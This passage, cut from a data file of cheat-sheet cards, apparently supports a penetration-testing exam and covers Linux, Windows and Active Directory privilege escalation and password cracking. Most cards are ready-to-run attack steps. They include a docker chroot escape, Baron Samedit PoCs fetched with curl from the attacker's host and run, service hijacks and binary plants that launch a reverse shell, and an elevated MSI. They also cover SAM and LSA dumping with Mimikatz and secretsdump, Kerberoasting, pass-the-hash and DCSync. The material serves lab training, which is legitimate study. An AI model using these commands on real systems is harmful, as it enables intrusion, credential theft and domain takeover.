    dead: "No env_keep. Or ldd says 'not a dynamic executable'. Or you planted an empty file and the loader says 'file too short' / undefined symbol. A stub must export the symbols the binary actually uses, or the constructor never runs. That is not a finding. The variable is stripped, or the binary is static. Do not plant more files.",
    next: "Prefer a small library from ldd. If symbols are missing, the process dies before your code. That is a failed hijack, not 'sudo blocked you'. The Scripts section has ld_library_path_check.py.",
  },
  {
    id: "lin-creds",
    section: "Linux",
    title: "Credentials on disk",
    look: "History, config files, .git, id_rsa, reused passwords for the next user or for root. A finding is a password in history or a config that su or ssh accepts. The word password inside a help file is noise. Do not grep the whole disk after the first real secret. Try it for every local user and for root before you continue.",
    cmd: `cat ~/.bash_history
find /home /opt /var/www -type f -readable \\( -name '*.conf' -o -name '*.config' -o -name '*.php' -o -name 'id_rsa' -o -name '.git' \\) 2>/dev/null | head
grep -RIn --exclude-dir=proc 'password' /home /opt /var/www 2>/dev/null | head
grep -n -i password ~/.bash_history`,
    alive: "A password in history or a config that matches another user. su or ssh works. That output is the finding. A secret that su or ssh accepts. Stay on that login.",
    dead: "grep hits the word password inside a help file and nowhere else. That is not a finding. grep hit the word password in a manual. Do not treat it as a credential.",
    next: "Try the password for every local user and for root before you continue.",
  },
  {
    id: "lin-groups",
    section: "Linux",
    title: "Groups, docker, lxd",
    look: "id shows docker or lxd. That is root if the daemon is running. Writable /etc/passwd is rarer and obvious. A finding is docker or lxd in id, with the daemon running, or a writable /etc/passwd. groups that are only users, and passwd not writable, is noise. Docker not installed is noise. Do not apt install docker on the exam box.",
    cmd: `id
ls -la /etc/passwd /etc/shadow
# docker
docker image ls
docker run -v /:/mnt --rm -it alpine chroot /mnt sh`,
    alive: "uid=0 inside the container with the host filesystem mounted, or you can write /etc/passwd. That output is the finding. uid 0 inside the container with the host mounted, or you can write passwd. Read proof.txt from there.",
    dead: "groups are only users, and passwd is not writable. Docker not installed. That is not a finding. No docker group and passwd is not writable. Leave this card. Baron is next only because the earlier list was clean.",
    next: "From the chroot, you are root on the host. Read proof.txt. If docker is not installed, the Baron cards are next, and only because the list above was clean.",
  },
  {
    id: "lin-baron",
    section: "Linux",
    title: "Baron Samedit 1 — version",
    look: "The misconfig list is dead and sudo itself is old. CVE-2021-3156 is a bug in the sudo binary. It is not a kernel bug and it does not need a sudoers entry. A password prompt on sudo -l changes nothing. A finding is a sudo version inside 1.8.2 through 1.8.31p2's predecessor, or 1.9.0 through 1.9.5p1, and the binary is setuid. 1.8.31p2, 1.9.5p2, and anything newer are noise. A missing setuid bit is noise. The version only earns the crash test. Do not fetch a PoC yet. A distro can backport the fix and still print an old number.",
    cmd: `sudo --version
ls -l "$(command -v sudo)"
# Vulnerable windows, both of them:
# 1.8.2 through 1.8.31p1. The fix in that branch is 1.8.31p2.
# 1.9.0 through 1.9.5p1. The fix is 1.9.5p2.
# 1.9.5p2, 1.9.6 and anything newer are patched.
# A distro can backport the fix and still print an old number. The next card is the real test.`,
    alive: `Sudo version 1.8.31
# or 1.8.31p1, or 1.9.5p1, or any build inside the two windows
# and ls shows an s in the owner execute position: -rwsr-xr-x root root
# That output is the finding. The version is inside the window and ls shows the setuid bit. Run the crash test. Do not run an exploit yet.`,
    dead: "1.8.31p2, 1.9.5p2, or newer. Or sudo is not setuid, so the s is missing. Stop. Do not fetch a PoC. That is not a finding. The version is patched, or sudo is not setuid. Stop. Do not download a PoC.",
    next: "The crash test. The version only earns you that test. It does not earn you an exploit yet.",
  },
  {
    id: "lin-baron-test",
    section: "Linux",
    title: "Baron Samedit 2 — prove it",
    look: "You have not downloaded anything. sudoedit -s / is the check. Patched sudo prints a usage line. Vulnerable sudo complains that / is not a regular file. A backported patch keeps the old version number and still prints usage. A finding is sudoedit: /: not a regular file, or a crash from the long input. A usage line means the box is patched, even if the version number looked old. That is noise. If it asks for a password, you typed sudo -s, not sudoedit -s. Do not fetch a PoC on a usage line.",
    cmd: `sudoedit -s /
# if that output is confusing, force the overflow. This is still a test, not the exploit.
sudoedit -s '\\' $(python3 -c 'print("A"*1000)')
# no python3
sudoedit -s '\\' $(perl -e 'print "A" x 1000')`,
    alive: `sudoedit: /: not a regular file
# or, from the long input
malloc(): corrupted top size
Aborted (core dumped)
# Segmentation fault is the same answer
# That output is the finding. not a regular file, or an abort. That earns one PoC. Stay on the next card.`,
    dead: `usage: sudoedit [-AknS] [-r role] [-t type] [-C num] [-g group] [-h host] [-p prompt] [-T timeout] [-u user] file ...
# The process did not abort. The box is patched. Stop.
# If it asks for a password, you typed sudo -s, not sudoedit -s.
# That is not a finding. usage: sudoedit, and the process did not abort. Baron is over. Do not dig a PoC. A password prompt means you typed the wrong command.`,
    next: "Only a crash or the 'not a regular file' line earns a PoC. A usage line ends Baron Samedit.",
  },
  {
    id: "lin-baron-run",
    section: "Linux",
    title: "Baron Samedit 3 — run it",
    look: "Use the Python PoC you already practised if python3 exists. It avoids gcc. A C PoC is compiled on this box, never on Kali. One target from the PoC's list. A second target only if the first says it failed. Then you stop. A finding is uid=0 from the PoC you already practised. The PoC printing failed, twice, is noise. Do not switch to a kernel exploit because Baron failed. One more target from that PoC's own list, then stop.",
    cmd: `# Kali. The file is the PoC you practised, already on disk.
cd ~/exam/<ip>/shells
python3 -m http.server 80
# target
cd /tmp
curl -o baron.py http://<KALI>/baron.py
python3 baron.py
id
# C PoC, only if there is no python3. Compile here.
curl -o baron.c http://<KALI>/baron.c
gcc baron.c -o baron
./baron
id`,
    alive: `uid=0(root) gid=0(root) groups=0(root)
# then
cat /root/proof.txt
# That output is the finding. uid=0 and proof.txt. Screenshot before anything else. A new password is one spray, not a second exploit.`,
    dead: "The PoC prints failed, or it drops you back at your user. One more target from that PoC's own list. If that fails too, the test in the previous card was misread. Stop. Do not switch to a kernel exploit. That is not a finding. failed, or you are still your user, after the one extra target. Stop Baron. Do not start a kernel exploit in the same breath.",
    next: "Screenshot id, hostname, and proof.txt before you do anything else. A new password in root's files is a spray of one password, not a second exploit.",
  },
  {
    id: "lin-baron-fail",
    section: "Linux",
    title: "Baron Samedit 4 — when the build fails",
    look: "Three messages that mean you broke the file, not that sudo is safe. None of them means you should start a kernel exploit. A finding is file saying a real ELF, static if you built it on Kali, and the program actually starts. GLIBC_2.34 after another dynamic build is noise. head showing a doctype, or a 441-byte file, is the web page. Do not start a kernel exploit because the build failed.",
    cmd: `# GLIBC_2.34 not found
# You compiled on Kali and copied the binary. Delete it. Compile on the target.
# If the target has no gcc, rebuild on Kali with -static and check the next line.
file ./baron
gcc -static baron.c -o baron
file ./baron
# invalid preprocessing directive #Exploit
# Delete every line before the first #include. Those are the Exploit-DB banner, not C.
# missing terminating " character
# A string was split across two lines. Put it back on one line.
file baron.py
head -n 2 baron.py`,
    alive: "file says ELF, statically linked if you built it on Kali, and python3 baron.py or ./baron actually starts. That output is the finding. The binary starts. One run. If it does not print uid=0, Baron is over.",
    dead: "The same GLIBC line after another dynamic build. Or head shows <!DOCTYPE. You downloaded the web page. A 441-byte file is that page. That is not a finding. The same GLIBC line, or an HTML download. Fix the build once. Do not treat a broken file as a patched sudo.",
    next: "One fixed build, one run. If it runs and does not give uid=0, Baron is over. The kernel card is next only if uname is also old.",
  },
  {
    id: "lin-kernel",
    section: "Linux",
    title: "Kernel last",
    look: "uname is old and every card above is dead, including the Baron crash test. PwnKit is pkexec --version, not uname. Dirty Pipe is only kernel 5.8 through 5.16.10. A random Exploit-DB kernel is not the next step. A finding is one public local bug you have practised for this exact uname, and only after Baron and pkexec are dead. A high Ubuntu patch number, or a PoC that fails once, is noise. uname looking old is not enough. Do not try a second kernel exploit.",
    cmd: `uname -a
pkexec --version
# Dirty Pipe only if the number is 5.8 through 5.16.10
# one PoC you have already compiled for that exact range`,
    alive: "A version string that matches one public local bug you have practised for that exact build, and Baron and pkexec were already dead. That output is the finding. The exact build you practised, with the earlier cards already dead. One compile, one run.",
    dead: "Ubuntu with a high patch number, or Server-style kernels with backports. uname looking old is not enough. If the one PoC fails, stop. That is not a finding. A backported kernel, or the one PoC failed. Stop. The Linux list is finished.",
    next: "One exploit. Compile it with the Compile cards. If it fails once, the Linux list is finished.",
  },
  {
    id: "win-land",
    section: "Windows",
    title: "Landing checks",
    look: "Who you are, integrity, privileges, and whether this is a service account. NT AUTHORITY\\SERVICE is not SYSTEM. High integrity without Administrators is not admin. A finding is SeImpersonate enabled, membership in Administrators, or whoami as nt authority\\system. NT AUTHORITY\\SERVICE, BUILTIN\\Users, and High integrity without Administrators are noise. Do not call yourself admin. SeChangeNotifyPrivilege is not a Potato.",
    cmd: `whoami
whoami /all
whoami /priv
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
hostname
net user
net localgroup administrators`,
    alive: `SeImpersonatePrivilege  Impersonate a client  Enabled
BUILTIN\\Administrators
# or whoami is nt authority\\system
# That output is the finding. SeImpersonate, or you are already SYSTEM or a local admin. If SeImpersonate is listed, Potatoes before services. Disabled still counts.`,
    dead: `BUILTIN\\Users
NT AUTHORITY\\SERVICE
Mandatory Label\\High Mandatory Level
# and Administrators is missing
# That is not a finding. Users or SERVICE, or High integrity with Administrators missing. Do not skip to a kernel bug. Services and creds are next.`,
    next: "If SeImpersonate is listed, go to Potatoes before services. If not, services and creds.",
  },
  {
    id: "win-svc-perm",
    section: "Windows",
    title: "Weak service permissions",
    look: "Your user has SERVICE_CHANGE_CONFIG or SERVICE_ALL_ACCESS, and the service runs as LocalSystem. You change binPath. You do not replace the exe. Penelope is listening before sc start. A finding is SERVICE_CHANGE_CONFIG or SERVICE_ALL_ACCESS on a LocalSystem service, then whoami as nt authority\\system after sc start. SERVICE_QUERY_CONFIG is noise. Access is denied on sc config or sc start is noise. Do not reboot a DEMAND_START service you cannot start.",
    cmd: `accesschk.exe /accepteula -uwcqv <user> *
sc qc <svc>
# success so far: SERVICE_CHANGE_CONFIG and SERVICE_START_NAME : LocalSystem
sc config <svc> binPath= "C:\\Users\\Public\\shell.exe"
sc stop <svc>
sc start <svc>
whoami`,
    alive: `RW <user>
  SERVICE_CHANGE_CONFIG
SERVICE_START_NAME : LocalSystem
# then sc start runs, and whoami prints
nt authority\\system
# That output is the finding. You can change the service, it runs as LocalSystem, and the new process is SYSTEM. Write the original binPath down.`,
    dead: "accesschk shows only SERVICE_QUERY_CONFIG. Or sc config says Access is denied. Or sc start says Access is denied and START_TYPE is DEMAND_START, so a reboot will not save you. That is not a finding. You can only query the service, or config and start are denied. Do not plant a binary and hope for a reboot.",
    next: "The space after binPath= is required. Quote the service name only when the name itself contains a space. Write the original BINARY_PATH_NAME down before you change it.",
  },
  {
    id: "win-unquoted",
    section: "Windows",
    title: "Unquoted service path",
    look: "Three things, all of them. The binary path has a space and no quotes. The service runs as LocalSystem. A folder before one of those spaces is writable by you. Windows walks the path from the left and stops at each space. It does not try names in alphabetical order. A finding is an unquoted path with a space, LocalSystem, and (M), (F), or FILE_ADD_FILE on a folder Windows will actually try, then a SYSTEM callback. A quoted path is noise. (RX) on every parent is noise. C:\\Program.exe is almost never writable. Do not drop an exe in every folder.",
    cmd: `# 1. Candidates. Drop Windows services and anything already quoted.
wmic service get name,pathname,startname,startmode | findstr /i /v "C:\\Windows\\" | findstr /i /v """
# 2. One service. Read BINARY_PATH_NAME and SERVICE_START_NAME.
sc qc <svc>
# Example path, not a command:
#   C:\\Program Files\\Unquoted Path Service\\common files\\svc.exe
# Windows tries, in this order, then the real exe:
#   C:\\Program.exe
#   C:\\Program Files\\Unquoted.exe
#   C:\\Program Files\\Unquoted Path.exe
#   C:\\Program Files\\Unquoted Path Service\\common.exe
# 3. Which of those folders can you write? (M), (F), or FILE_ADD_FILE.
icacls "C:\\Program Files"
icacls "C:\\Program Files\\Unquoted Path"
icacls "C:\\Program Files\\Unquoted Path Service"
# 4. Plant the reverse shell under the name Windows will try.
# Penelope is already listening. If "Unquoted Path" is writable:
copy C:\\Users\\Public\\shell.exe "C:\\Program Files\\Unquoted.exe"
# If only the next folder is writable:
copy C:\\Users\\Public\\shell.exe "C:\\Program Files\\Unquoted Path Service\\common.exe"
# 5. Restart. Then confirm.
sc stop <svc>
sc start <svc>
whoami`,
    alive: `BINARY_PATH_NAME   : C:\\Program Files\\Unquoted Path Service\\common files\\svc.exe
SERVICE_START_NAME : LocalSystem
# icacls on one parent shows (M) or (F) or FILE_ADD_FILE for you
# sc start runs, Penelope receives the callback, and whoami prints
nt authority\\system
# That output is the finding. The path is unquoted, the account is LocalSystem, one parent is writable, and whoami is SYSTEM. One plant, one restart.`,
    dead: "The path is wrapped in quotes. Or every folder you would plant in is (RX). C:\\ and C:\\Program Files are usually not writable, so C:\\Program.exe is almost never the plant. Access is denied on copy means that folder was the wrong one. That is not a finding. The path is quoted, or every folder you would plant in is (RX). Access is denied on copy means that folder was wrong. Do not keep dropping files.",
    next: "One plant, one restart. If sc start says Access is denied and the service is not AUTO_START, park it. Do not drop exe files in every folder.",
  },
  {
    id: "win-file",
    section: "Windows",
    title: "Writable service binary",
    look: "icacls on the service exe itself shows you can overwrite it, and sc qc says LocalSystem. This is not an unquoted path. An unquoted path does not make the existing exe writable. A finding is (F), (M), or FILE_WRITE_DATA on the service exe itself, copy succeeds, and whoami is SYSTEM. Access is denied on the copy is noise. A writable folder is a different card. An unquoted path is the previous card. Do not mix them.",
    cmd: `sc qc <svc>
icacls "C:\\Program Files\\Vendor\\svc.exe"
copy "C:\\Program Files\\Vendor\\svc.exe" C:\\Users\\Public\\svc.exe.bak
copy /Y C:\\Users\\Public\\shell.exe "C:\\Program Files\\Vendor\\svc.exe"
sc stop <svc> & sc start <svc>
whoami`,
    alive: "icacls shows (F), (M), or FILE_WRITE_DATA for you or Everyone. copy prints 1 file(s) copied. whoami prints nt authority\\system. That output is the finding. You overwrote the exe and the new process is SYSTEM. Keep the .bak.",
    dead: "Access is denied on the copy. The folder being writable is a different card. The path being unquoted is the previous card. That is not a finding. The copy is denied. Do not treat a writable directory or an unquoted path as this bug.",
    next: "The .bak is the original. Put it back after the screenshot if the service matters. Penelope was listening before sc start.",
  },
  {
    id: "win-aie",
    section: "Windows",
    title: "AlwaysInstallElevated",
    look: "Both HKLM and HKCU must be 0x1. One hive is not enough. The MSI is a Windows reverse shell. Penelope is listening before msiexec. A finding is both HKLM and HKCU AlwaysInstallElevated equal to 0x1, then a SYSTEM session from the MSI. One hive, 0x0, or a missing key is noise. Do not run msiexec on a single 0x1.",
    cmd: `reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated
reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated
# both printed 0x1. Then, on the target:
msiexec /quiet /qn /i C:\\Users\\Public\\setup.msi
whoami`,
    alive: "Both queries print 0x1. msiexec returns, Penelope shows a session, and whoami prints nt authority\\system. That output is the finding. Both values are 0x1 and whoami is SYSTEM. One install.",
    dead: "The system was unable to find the specified registry key, or one of the two values is 0x0. Do not run msiexec on a single 0x1. That is not a finding. The key is missing or only one hive is 0x1. Do not run the MSI.",
    next: "The MSI is built on Kali with the msfvenom builder, format msi, before you copy it to Public. One install.",
  },
  {
    id: "win-potato",
    section: "Windows",
    title: "Potatoes",
    look: "SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege is listed. Disabled still counts. Missing means skip the whole family. This is not Incognito and not a stolen token. A finding is whoami printing nt authority\\system from PrintSpoofer or GodPotato. The privilege name missing from whoami /priv is noise. Skip the whole family. A 441-byte exe is an HTML download, not a failed Potato. Do not spray a third tool after two real failures.",
    cmd: `whoami /priv
sc query spooler
systeminfo | findstr /C:"System Type"
# spooler RUNNING, try PrintSpoofer first
PrintSpoofer.exe -i -c cmd
# else
GodPotato-NET4.exe -cmd "cmd /c whoami"
dir C:\\Users\\Public\\PrintSpoofer.exe C:\\Users\\Public\\GodPotato-NET4.exe`,
    alive: `whoami
nt authority\\system
# That output is the finding. nt authority\\system. Stop. You are done with Potatoes.`,
    dead: "Privilege name not in the list. Or 'cannot execute the specified program' because the exe is 441 bytes. Check dir. A real build is hundreds of KB. That is not a finding. The privilege is absent, or the exe is 441 bytes, or two real tools failed once each. Do not download another Potato.",
    next: "One tool, once. If both fail, stop spraying and go back to services and files.",
  },
  {
    id: "win-tasks",
    section: "Windows",
    title: "Tasks, startup, autoruns",
    look: "A scheduled task, a Run key, or the Startup folder points at a file you can replace, and that task runs as SYSTEM or an admin. Reading the key is not the bug. Replacing the target is. A finding is Run As User SYSTEM, (F) or (M) on that exe, and whoami SYSTEM after schtasks /run. Being able to read the task list is noise. HKCU Run runs as you and is not privilege escalation. Do not sit on a logon you cannot trigger.",
    cmd: `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run Run As User"
icacls "C:\\Program Files\\Vendor\\job.exe"
icacls "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp"
reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run
reg query HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run
# task exe is writable and Run As User is SYSTEM
copy /Y C:\\Users\\Public\\shell.exe "C:\\Program Files\\Vendor\\job.exe"
schtasks /run /tn "\\Vendor\\job"
whoami`,
    alive: "Run As User is SYSTEM, icacls on that exe shows (F) or (M), schtasks /run says SUCCESS, and whoami prints nt authority\\system. That output is the finding. SYSTEM task, writable exe, SUCCESS, SYSTEM shell. One run.",
    dead: "You can read the tasks and the Run keys, and icacls on every target is (RX). HKCU Run runs as you, which is not privilege escalation. That is not a finding. You can read the keys and every target is (RX), or the run key is HKCU. Do not wait on a logon that is not coming.",
    next: "If /run says Access is denied, the file still waits for the next logon of that account. Note it and keep going. Do not sit on that logon.",
  },
  {
    id: "win-creds",
    section: "Windows",
    title: "Credential files",
    look: "PowerShell history, unattend, web.config, cmdkey, Winlogon defaults. History is how lab boxes leak the next user's password. A finding is a clear password in history or unattend that is in Administrators. The word password inside a help page, and cmdkey saying none, is noise. Do not run findstr across the whole disk before you have read history and the known unattend paths. Try the password with evil-winrm or runas before Mimikatz.",
    cmd: `cmdkey /list
type %APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt
dir /s /b C:\\*unattend*.xml C:\\*sysprep*.inf 2>nul
findstr /si password *.xml *.config *.txt *.ini 2>nul`,
    alive: "A clear password in history or unattend that is in Administrators. That output is the finding. A password that lands you in Administrators. Stay on that login.",
    dead: "findstr prints the word password inside a help page and cmdkey says no stored credentials. That is not a finding. Help text and an empty cmdkey list. Do not keep searching the same extensions.",
    next: "Try that password with evil-winrm or runas before you touch Mimikatz.",
  },
  {
    id: "win-sam",
    section: "Windows",
    title: "SAM and LSA",
    look: "You are already admin. 32-bit Mimikatz on a 64-bit OS fails with 0x00000005. That is the wrong binary, not an empty SAM. A finding is local NTLM hashes, or a _SC_ secret with cur/text. 0x00000005 from an x86 build on a 64-bit OS is the wrong binary, not an empty SAM. DPAPI and NL$KM blobs are keys, not logins. NT Service lines with no cur/text are empty. Do not crack a hash you can pass.",
    cmd: `# reliable
reg save HKLM\\SAM C:\\Users\\Public\\sam.save
reg save HKLM\\SYSTEM C:\\Users\\Public\\system.save
reg save HKLM\\SECURITY C:\\Users\\Public\\security.save
# Kali
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL

# if you use Mimikatz, it must be the x64 build, elevated
privilege::debug
token::elevate
lsadump::sam
lsadump::secrets`,
    alive: "Local user NTLM hashes, or a _SC_ secret with cur/text (a service password). That output is the finding. Hashes or a service password in cur/text. Pass the hash or type the cur/text password.",
    dead: "Handle on memory (0x00000005) or RegOpenKeyEx SAM (0x00000005) from an x86 build. Banner says (x86). DPAPI_SYSTEM and NL$KM hex blobs are keys, not logins. NT Service\\ lines with no cur/text are empty. That is not a finding. 0x00000005 from an x86 binary, or a blob with no cur/text. Get the x64 build or stop. Do not call an empty secret a password.",
    next: "Crack or pass-the-hash the SAM users. Only cur/text under _SC_ is a password you can type.",
  },
  {
    id: "win-kernel",
    section: "Windows",
    title: "Kernel last",
    look: "systeminfo shows an old build and very few hotfixes, and every card above was dead. Potatoes and services come first. A finding is an old build with almost no hotfixes, and one issue you can run for that architecture, after every card above was dead. Server 2022 or Windows 10/11 with a long hotfix list is noise. Do not compile kernel exploits there.",
    cmd: `systeminfo > C:\\Users\\Public\\sys.txt
wmic qfe get HotFixID,InstalledOn
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"Hotfix"`,
    alive: "An old build (for example 14393 with almost no KBs) and a suggester that names one issue you can actually run for that architecture. That output is the finding. One named issue for that exact arch, with services and creds already dead. One run.",
    dead: "Server 2022 or Windows 10/11 with a long hotfix list. Do not compile kernel exploits there. That is not a finding. A long hotfix list. Stop. Do not compile.",
    next: "Match x64 vs x86. One exploit. If it fails once, stop.",
  },
  {
    id: "ad-start",
    section: "Active Directory",
    title: "Are you on a domain?",
    look: "whoami /all shows a domain, or ipconfig shows a DNS suffix. WORKGROUP means this page does not apply. A finding is a domain name, a DC, and nxc showing [+] or (Pwn3d!). Domain name WORKGROUP is noise. This page does not apply. Do not spray rockyou at a DC. Invalid creds do not go into BloodHound.",
    cmd: `whoami /all
ipconfig /all
nltest /dclist:<domain>
# from Kali, once you have any domain cred
nxc smb <cidr> -u <user> -p '<pass>'`,
    alive: "A domain name and a domain controller. nxc marks one host (Pwn3d!) or at least [+] for valid creds. That output is the finding. A domain and a DC, and the password works. Enumerate. Do not celebrate and do not DCSync yet.",
    dead: "Domain name : WORKGROUP. Stop. Finish the local box. That is not a finding. WORKGROUP. Finish the local box. Do not open AD cards.",
    next: "Or open Builders and pick nxc. Valid creds go into BloodHound and the roast checks. Invalid creds do not. Do not spray rockyou at a DC.",
  },
  {
    id: "ad-enum",
    section: "Active Directory",
    title: "Enum with creds",
    look: "Users, groups, computers, and anything with a description or an SPN. You are looking for a path, not a complete phone book. A finding is adminCount, a password in a description, or a BloodHound path of a few edges to Domain Admins. A domain user with no outbound edges and no SPNs is noise. More LDAP will not invent a path. Local privesc on the box you are on is next. Do not collect three times.",
    cmd: `nxc smb <dc> -u <user> -p '<pass>' --users
nxc smb <dc> -u <user> -p '<pass>' --groups
bloodhound-python -u <user> -p '<pass>' -d <domain> -ns <dc> -c All --zip`,
    alive: "A user with adminCount, a description containing a password, or a BloodHound path from your user to Domain Admins. That output is the finding. A password in a description or a short path. Follow the first edge only.",
    dead: "You are a domain user with no outbound edges and no SPNs. Local privesc on the box you are on is the next step, not more LDAP. That is not a finding. No edges and no SPNs. Do not dump LDAP again. Go back to the local host.",
    next: "Follow the shortest BloodHound path. Do not collect three times.",
  },
  {
    id: "ad-roast",
    section: "Active Directory",
    title: "Kerberoast and AS-REP",
    look: "Kerberoast: a user with an SPN. AS-REP: a user with 'Do not require pre-auth'. Both give you a hash to crack, not a shell. A finding is a $krb5tgs$ or $krb5asrep$ line that later says Cracked. No entries, or hashcat exhausting rockyou, is noise. A long random service password will not fall. Do not start a mask. The hash is not a shell until it cracks or you can pass it.",
    cmd: `impacket-GetUserSPNs <domain>/<user>:'<pass>' -dc-ip <dc> -request
impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip <dc> -no-pass
# crack
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt`,
    alive: "$krb5tgs$23$ or $krb5asrep$18$ and later hashcat says Cracked. That output is the finding. A hash and then Cracked. Try the clear password on the host that service runs on.",
    dead: "No entries, or hashcat exhausts rockyou. A service account with a long random password will not fall. Move on. That is not a finding. No SPN, no AS-REP account, or rockyou is exhausted. Move on. Do not keep cooking the hash.",
    next: "The clear password is tried everywhere, especially on the host that service runs on.",
  },
  {
    id: "ad-pth",
    section: "Active Directory",
    title: "Pass the hash",
    look: "You have an NTLM hash for a local admin or a domain user who is admin somewhere. You do not need the clear password. A finding is (Pwn3d!) or a system shell on a host you did not already own. STATUS_LOGON_FAILURE is noise. (Pwn3d!) only on the machine you already own is noise. A workgroup SAM hash does not open a DC. Do not assume the new shell is SYSTEM until whoami says so.",
    cmd: `nxc smb <targets> -u <user> -H <ntlm> --local-auth
nxc smb <targets> -u <user> -H <ntlm>
impacket-psexec <domain>/<user>@<ip> -hashes :<ntlm>`,
    alive: "(Pwn3d!) or a system shell. That output is the finding. A new (Pwn3d!) host or a shell. Landing checks again. Do not assume SYSTEM.",
    dead: "STATUS_LOGON_FAILURE, or Pwn3d only on the machine you already own. Hashes from a workgroup box do not magically open a DC. That is not a finding. Logon failure, or admin only where you already were. Do not point a workgroup hash at the DC.",
    next: "The new host gets the Windows landing checks again. Do not assume SYSTEM.",
  },
  {
    id: "ad-dcsync",
    section: "Active Directory",
    title: "DCSync and domain admin",
    look: "You are already a domain admin, or BloodHound shows Replication rights. This dumps hashes. It is the end of the domain, not a foothold. A finding is krbtgt and the Administrator NTLM. NTSTATUS access denied is noise. You are not there yet. Do not retry secretsdump hoping the rights appear. Go back to the BloodHound path. A golden ticket is persistence, not the score.",
    cmd: `impacket-secretsdump <domain>/<user>:'<pass>'@<dc>
nxc smb <dc> -u administrator -H <nt>`,
    alive: "krbtgt and Administrator NTLM in the output. That output is the finding. krbtgt and Administrator. Pass the Administrator hash to the DC and read proof.txt.",
    dead: "NTSTATUS access denied. You are not there yet. Go back to the BloodHound path. That is not a finding. Access denied. Do not dump again. You do not have replication rights.",
    next: "Pass the Administrator hash to the DC and read proof.txt. A golden ticket is persistence, not required to score the set.",
  },
  {
    id: "pw-id",
    section: "Passwords",
    title: "Identify the hash",
    look: "The prefix tells you the mode. Guessing -m wastes the run. A finding is a named mode: NTLM 1000, NetNTLMv2 5600, Kerberos 13100, AS-REP 18200, or bcrypt 3200. hashid saying Unknown while the line still has a username: prefix is noise. Strip the name or keep user:hash only for the tool that wants it. Do not guess -m. An NTLM for a domain admin is passed, not cracked.",
    cmd: `hashid '<hash>'
# or
john --list=formats | head`,
    alive: `NTLM, mode 1000
NetNTLMv2, mode 5600
Kerberos 5 TGS-REP etype 23, mode 13100
AS-REP, mode 18200
bcrypt, mode 3200
# That output is the finding. A mode you can name. One rockyou run in that mode, or pass the NT hash.`,
    dead: "hashid says Unknown and the string still has a username: prefix. Strip the name before you crack. Keep user:hash only for the tool that wants it. That is not a finding. Unknown, because the username is still on the line. Fix the line. Do not start hashcat on it.",
    next: "Or open Builders and pick identify. Paste the messy line. It writes the hashcat file and the John file. One mode, rockyou first. If the hash is NTLM from a domain admin, pass it instead of cracking it.",
  },
  {
    id: "pw-john",
    section: "Passwords",
    title: "John",
    look: "John wants its own format for SSH keys, zip, and some Linux hashes. hashcat is usually better for NTLM and Kerberos. A finding is user:password or id_key:thepassword from --show. No password hashes loaded is noise: the file is still OpenSSH armor, or you only have passwd with an x. Exhausted means it is not in rockyou. Do not start a rules marathon unless this is the only lead.",
    cmd: `# SSH key
ssh2john id_key > key.hash
john --wordlist=/usr/share/wordlists/rockyou.txt key.hash
john --show key.hash

# Linux shadow
unshadow passwd shadow > unshadowed.txt
john --wordlist=/usr/share/wordlists/rockyou.txt unshadowed.txt`,
    alive: `id_key:thepassword
user:password
# That output is the finding. A password. Use it. Do not keep the cracker running.`,
    dead: "No password hashes loaded. The file is still OpenSSH armor or you pointed john at the wrong half. Or 'exhausted' with no crack: the password is not in rockyou. That is not a finding. No hashes loaded, or exhausted. Fix the file format or stop. Do not point john at the raw key.",
    next: "Or open Builders and pick john. Use the password. Do not start a rules marathon in the exam unless this is the only lead.",
  },
  {
    id: "pw-hashcat",
    section: "Passwords",
    title: "Hashcat",
    look: "Mode, then a clean hash file, then rockyou. Status Cracked is the only success. A finding is Status Cracked and a password from --show. Separator unmatched or Token length exception is the wrong -m or a dirty line. That is noise, not a strong password. Exhausted means it is not in the wordlist. Do not leave a GPU run you are not watching.",
    cmd: `hashcat -m 1000 ntlm.txt /usr/share/wordlists/rockyou.txt
hashcat -m 5600 netntlmv2.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
hashcat -m 1000 ntlm.txt --show`,
    alive: `Status...........: Cracked
user:password
# That output is the finding. Cracked, and --show prints the password. Spray that one secret by hand.`,
    dead: "Separator unmatched or Token length exception: wrong -m or extra fields in the line. Exhausted: not in the wordlist. That is not a finding. A format error, or Exhausted. Fix the mode or stop. Do not start a mask.",
    next: "Or open Builders and pick hashcat. Show, copy the password, spray it. A GPU session you cannot watch is not progress.",
  },
  {
    id: "pw-landed",
    section: "Passwords",
    title: "A password just appeared",
    look: "A config, a file, a crack, or a page just gave you a secret. Write it down before the next command. Then try it in this order. A spray is the last step, not the first. A finding is [+] or a shell on a host you could already see, and the password written down with where it came from. Spraying the subnet before you try the box it came from is noise. Closing the note so the password exists only on the screen is noise. A spray is last, not first.",
    cmd: `# write it. user, password, where it came from, which host
# 1. the same service that revealed it. one login
# 2. the other open ports on THAT host
nxc smb <ip> -u <user> -p '<pass>'
nxc winrm <ip> -u <user> -p '<pass>'
ssh <user>@<ip>
# web form and the database, by hand, once
# 3. if the name looks like a domain user, the DC only
nxc smb <dc> -u <user> -p '<pass>'
# 4. only if the DC said [+], one spray of this password
#    the spray card. not rockyou`,
    alive: "[+] or a shell on a host you could already see, and the password is in your notes. That output is the finding. A hit, and the secret is in your notes. That host is a new landing.",
    dead: "You sprayed the subnet before you tried it on the box it came from. Or you closed the note and the password was only on the screen. That is not a finding. You sprayed first, or you lost the password. Do not continue until it is written down and tried on the source host.",
    next: "A hit is a new landing. No hit for that user: the reuse card, then the spray card.",
  },
  {
    id: "pw-reuse",
    section: "Passwords",
    title: "Password reuse",
